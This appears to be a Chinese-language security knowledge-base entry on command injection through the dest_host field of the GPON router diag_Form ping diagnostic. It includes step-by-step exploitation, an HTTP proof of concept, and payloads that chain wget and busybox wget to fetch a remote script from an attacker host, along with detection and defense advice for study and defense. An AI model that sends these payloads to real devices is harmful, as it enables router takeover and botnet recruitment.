---
id: iot-gpon-diag-form-ping-dest-host-command-injection-wget
title: GPON 路由器 diag_Form 诊断 ping 命令注入：POST /GponForm/diag_Form?images/ 的 dest_host 用分号或反引号拼接 wget 下载远程脚本
type: scenario
domain: iot
path: iot
technique: gpon-diag-form-dest-host-ping-command-injection
tags:
- iot
- gpon
- router
- command-injection
- rce
- http
- wget
- form-injection
- botnet
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1396
  verified_at: '2026-12-19T22:50:34+08:00'
  notes: '已对照原文与截图（img/02 的 POST /GponForm/diag_Form?images/ 请求模板与 Content-Type: text/plain、img/04 的 dest_host 反引号 busybox wget 串）核对 GPON 诊断 ping 命令注入；原文未给设备型号/固件版本与响应回显，confidence=medium'
url: /docs/iot/iot-gpon-diag-form-ping-dest-host-command-injection-wget/
draft: false
kb_aliases:
- GPON diag_Form 命令注入
- GponForm diag_Form dest_host
- GPON 路由器 RCE
- XWebPageName=diag 注入
- diag_action=ping 命令注入
- GPON 路由器 wget 下载
- dest_host 命令注入
---

## 一句话结论

GPON 光猫/路由器 Web 管理端的 `diag_Form` 网络诊断表单（`diag_action=ping`）把 `dest_host` 参数直接拼进系统 ping 命令且不过滤 shell 元字符：向 `/GponForm/diag_Form?images/` POST 一段表单体，令 `dest_host=wget;wget -qO - http://<server>/gpon.php?...`（或用反引号包住 `busybox wget -qO - URL`），设备在跑 ping 的同时会执行攻击者的 `wget`，把远程 `gpon.php` 脚本下载回来——这是僵尸网络在 GPON 设备上的现成命令注入/载荷投递手法。

## 原理

- **诊断表单即命令入口**：该类 GPON Web 管理端用 `/GponForm/diag_Form`（原文 URL 为 `/GponForm/diag_Form?images/`）提供 ping 等诊断功能，POST 体形如 `XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=<目标>&ipv=0`。设备后端把 `dest_host` 的值拼进系统 ping 命令（如 `ping -c N <dest_host>`）后交给 shell 执行。
- **为什么能注入**：`dest_host` 未过滤 shell 元字符（`;`、反引号、`|`、`$()` 等）。
  - 分号串联：`dest_host=wget;wget -qO -http://<server>/gpon.php?port=80|8080` 使 shell 先执行 `ping ... wget`（很快失败），再执行 `;` 后面的 `wget -qO - http://.../gpon.php?...`，把远程脚本内容拉到标准输出。
  - 反引号命令替换：`dest_host=\`busybox wget -qO - http://<server>/gpon.php?port=8080\`` 在 `ping ... \`...\`` 中被替换为先执行 `busybox wget ...` 的输出，再用输出作 ping 的 host——适配自带 busybox 的嵌入式设备。
- **请求不是 urlencoded 表单**：原文请求模板用 `Content-Type: text/plain`（`Content-length: 121`）、`Host: {target}`、普通浏览器 UA，体里直接写表单串，目标路径带 `?images/`。
- **载荷去向**：`gpon.php` 只是远程脚本（原文未展开其内容，只出现 `wget -qO - .../gpon.php?port=...` 与 `hxxp://<server>/gpon.php?port=80|8080` 的 URL 字符串），僵尸网络借此在网关上执行后续下载/植入步骤。
- **原文证据范围**：原文（威胁情报报告）只在截图里给出样本内嵌的请求模板与两条 `dest_host` 字符串（分号 + `wget`；反引号 + `busybox wget`），未给具体厂商、型号、固件版本与漏洞分析，未给执行回显；故 confidence 记为 medium。

## 触发条件

- 目标为暴露 Web 管理界面的 GPON 光猫/路由器（原文只称 GPON 设备；管理口 80/8080 可达，可来自公网或内网穿透）。
- 管理端存在 `/GponForm/diag_Form` 一类 ping 诊断表单，`diag_action=ping` 时 `dest_host` 被拼进 shell 命令，且未过滤 `;`/反引号等元字符。
- 设备能出网访问攻击者服务器（或能被 DNS 解析），且本机具备 `wget`/`busybox wget` 等下载工具（嵌入式设备通常自带 busybox）。

## 利用步骤

1. 找到目标 GPON 设备的 Web 管理页面（常见 80 端口 / 8080），确认存在 `/GponForm/diag_Form` 诊断入口。
2. 构造 POST 请求：`Host: <target>`、`Content-Type: text/plain`，body 为 `XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=<payload>&ipv=0`。
3. 选择 payload 之一：
   - 分号串联：`dest_host=wget;wget -qO -http://<attacker>/gpon.php?port=80|8080`
   - 反引号命令替换：`dest_host=\`busybox wget -qO - http://<attacker>/gpon.php?port=8080\``
4. 发送后设备在诊断过程中执行 wget，访问攻击者 URL（可在服务器侧看到请求）；随后按对方脚本继续下发下一阶段文件（ELF 植入物等，原文未展开）。

## PoC

```http
POST /GponForm/diag_Form?images/ HTTP/1.1
Cache-Control: no-cache
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Host: {target}
Content-Type: text/plain
Content-length: 121

XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=wget;wget -qO -http://<attacker>/gpon.php?port=80|8080&ipv=0
```

```text
样本内另一条 dest_host 字符串（反引号命令替换 + busybox）：
XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=`busybox wget -qO - http://<attacker>/gpon.php?port=8080`&ipv=0
```

（原文截图中 `<attacker>` 处为攻击者服务器 IP，此处脱敏；原文未附响应回显。）

## 变体与关联

- 变体：载荷命令可按目标能力替换（`wget` / `busybox wget` / 其它命令，属同一 sink 的类推，原文未展开）；被替换到 ping 参数里的技巧包括 `;` 串联与反引号命令替换两种。
- 关联：其它路由器 ping/诊断表单命令注入 [[iot-dlink-apply-sec-cgi-ping-test-ping-ipaddr-newline-command-injection-cve-2019-16920]]；路由器 CGI 命令注入 [[iot-hg261gs-telnet-cgi-inputcmd-command-injection-root-telnet]]、[[iot-cisco-rv34x-upload-cgi-fileparam-command-injection-cve-2020-3451]]。
- 关联：GPON 设备的硬编码凭据/后门与栈溢出 [[iot-alcatel-lucent-i240wq-gpon-ote-http-telnet-backdoor-hardcoded-cred]]、[[iot-alcatel-lucent-i240wq-gpon-webmgr-usbform-strcpy-stack-overflow-heap-shellcode-cve-2019-3921]]。

## 检测与防御

- 检测：HTTP 流量中 `POST /GponForm/diag_Form`（含 `?images/` 等变体）且表单体含 `;`、反引号、`$(`、`|`、`wget` 等元字符；设备侧对 `dest_host` 做字符集校验，正常值应仅为域名/IP；出口监控网关设备异常外连 http 下载。
- 防御：升级固件/打补丁；关闭公网管理面（仅内网管理、改默认口令）；诊断功能不要用 shell 拼接命令（用 `inet_pton` 校验 `dest_host` 后以参数数组调用 ping），并对 `dest_host` 做白名单；限制网关出站访问。
